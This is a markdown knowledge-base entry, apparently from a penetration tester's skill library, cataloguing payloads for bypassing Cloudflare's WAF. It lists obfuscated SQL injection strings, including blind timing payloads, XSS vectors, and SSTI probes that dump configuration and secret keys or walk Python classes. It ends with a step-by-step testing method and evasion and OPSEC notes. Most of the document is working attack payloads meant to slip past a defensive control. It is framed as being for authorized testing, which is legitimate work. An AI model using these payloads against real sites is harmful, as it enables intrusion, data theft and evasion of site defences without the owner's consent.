---
title: Cloudflare WAF bypass payload catalog
slug: cf-waf-bypass-payloads
tags: [cloudflare, waf-bypass, sqli, xss, ssti, payloads]
date_learned: 2026-12-16
triggers:
  - cloudflare waf bypass
  - cf waf evasion
  - cloudflare 403 bypass
  - waf bypass payloads
  - cloudflare blocked payload
---

## What
Catalog of payload encoding/obfuscation techniques to bypass Cloudflare's managed
WAF ruleset for SQL injection, XSS, and SSTI testing during authorized pentests.

## Mechanism (why it works)
Cloudflare WAF uses pattern-matching rules (regex + ML) to detect attack payloads.
Obfuscation techniques exploit gaps in pattern matching: comment insertion, encoding
mismatches, whitespace alternatives, and syntax variations that the database/browser
still interprets but the WAF doesn't flag.

## When to use
- Standard payloads are returning 403 Forbidden from Cloudflare
- You've confirmed the target is behind Cloudflare WAF
- You need to reach the application to test whether it's actually vulnerable
- Note: bypassing WAF is step 1; the app still needs to be exploitable

## Steps / Commands / Code

### SQLi WAF Bypass Payloads

```
# Comment obfuscation (break up keywords):
' /**/OR/**/ 1=1-- -
' /**/UNION/**/SELECT/**/NULL-- -

# MySQL version-conditional comments:
' /*!50000OR*/ 1=1-- -
' /*!50000UNION*//*!50000SELECT*/ NULL-- -

# Nested/inline comments:
' OR/*!*/1/*!*/=/*!*/1-- -

# Whitespace alternatives (tab 0x09, newline 0x0a, carriage return 0x0d):
' OR%091=1-- -
' OR%0a1=1-- -

# LIKE operator (instead of = which is heavily filtered):
' OR 1 LIKE 1-- -

# Hex comparison (avoid plaintext numbers):
' OR 0x31=0x31-- -

# Pipe concatenation (avoid OR keyword):
'||(SELECT 1)-- -

# Double URL encoding (%25 = %, so %2527 = %27 = '):
%2527 OR 1=1-- -

# Unicode fullwidth characters:
＇ OR 1=1-- -    (U+FF07 fullwidth apostrophe)

# JSON duplicate key (second value may override first):
{"field":"safe","field":"' OR 1=1-- -"}

# BENCHMARK for blind timing (no SLEEP keyword):
' OR BENCHMARK(10000000,SHA1('x'))-- -

# Conditional timing (MySQL):
' OR IF(1=1,SLEEP(5),0)-- -
```

### XSS WAF Bypass Payloads

```html
<!-- SVG with onload (bypasses <script> blocking): -->
<svg/onload=alert(1)>

<!-- Details/ontoggle (less commonly filtered): -->
<details/open/ontoggle=alert(1)>

<!-- IMG onerror (classic but try encoding): -->
<img src=x onerror=alert(1)>

<!-- HTML entity encoding of JS function: -->
<svg onload=&#97;&#108;&#101;&#114;&#116;(1)>

<!-- Polyglot (multiple contexts): -->
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert())//

<!-- Double encoding: -->
%253Csvg%2520onload%253Dalert(1)%253E

<!-- Case variation: -->
<SvG/oNloAd=alert(1)>

<!-- Backtick instead of parentheses: -->
<svg onload=alert`1`>
```

### SSTI WAF Bypass Payloads

```
# Blade/Laravel:
${7*7}
{{7*7}}

# Jinja2 with URL-encoded block tags:
{%25 set x=7*7 %25}{{x}}

# ERB (Ruby):
<%= 7*7 %>

# Config dump (Laravel/Django):
{{config}}
{{settings.SECRET_KEY}}

# Attribute access bypass:
{{request['__class__']}}
{{''.__class__.__mro__[1].__subclasses__()}}
```

## Testing Methodology

```
1. Send a BASELINE request with normal input → record response (status, body, timing)
2. Send a CANARY with just a single quote (') → check if 200 or 403
3. If 403 on canary → WAF is filtering even basic metacharacters
4. If 200 on canary → try boolean blind: ' AND '1'='1 vs ' AND '1'='2
5. If 403 on boolean → try each bypass technique from the catalog above
6. For each bypass that gets past WAF (non-403):
   - Compare response to baseline (did the payload change behavior?)
   - For timing payloads: measure response time (>5s = potential blind SQLi)
7. For XSS: check if payload appears in response body unencoded
```

## Gotchas & detection/OPSEC notes
- **Cloudflare WAF filtering is location-dependent**: query params are heavily
  filtered; URL path segments and JSON POST bodies may not be filtered at all.
  Always test all three input locations. See [[cf-waf-sqli-path-bypass]].
- **Rate limiting**: too many WAF-triggering requests can get your IP temporarily
  banned (Cloudflare "I'm under attack" mode or IP block).
- **Custom rules**: target may have custom WAF rules beyond the managed set that
  catch these bypasses. Test incrementally.
- **WAF bypass ≠ vulnerability**: even if a payload reaches the app, the app may
  use parameterized queries (ORM), output encoding, or input validation.
- Cloudflare logs blocked and allowed requests — your bypass attempts are visible
  to the site operator in the Cloudflare dashboard.

## Related
- [[cf-waf-sqli-path-bypass]]
- [[cf-origin-ip-discovery]]
- [[cf-waf-header-spoof]]
- [[cf-waf-behavior-map]]
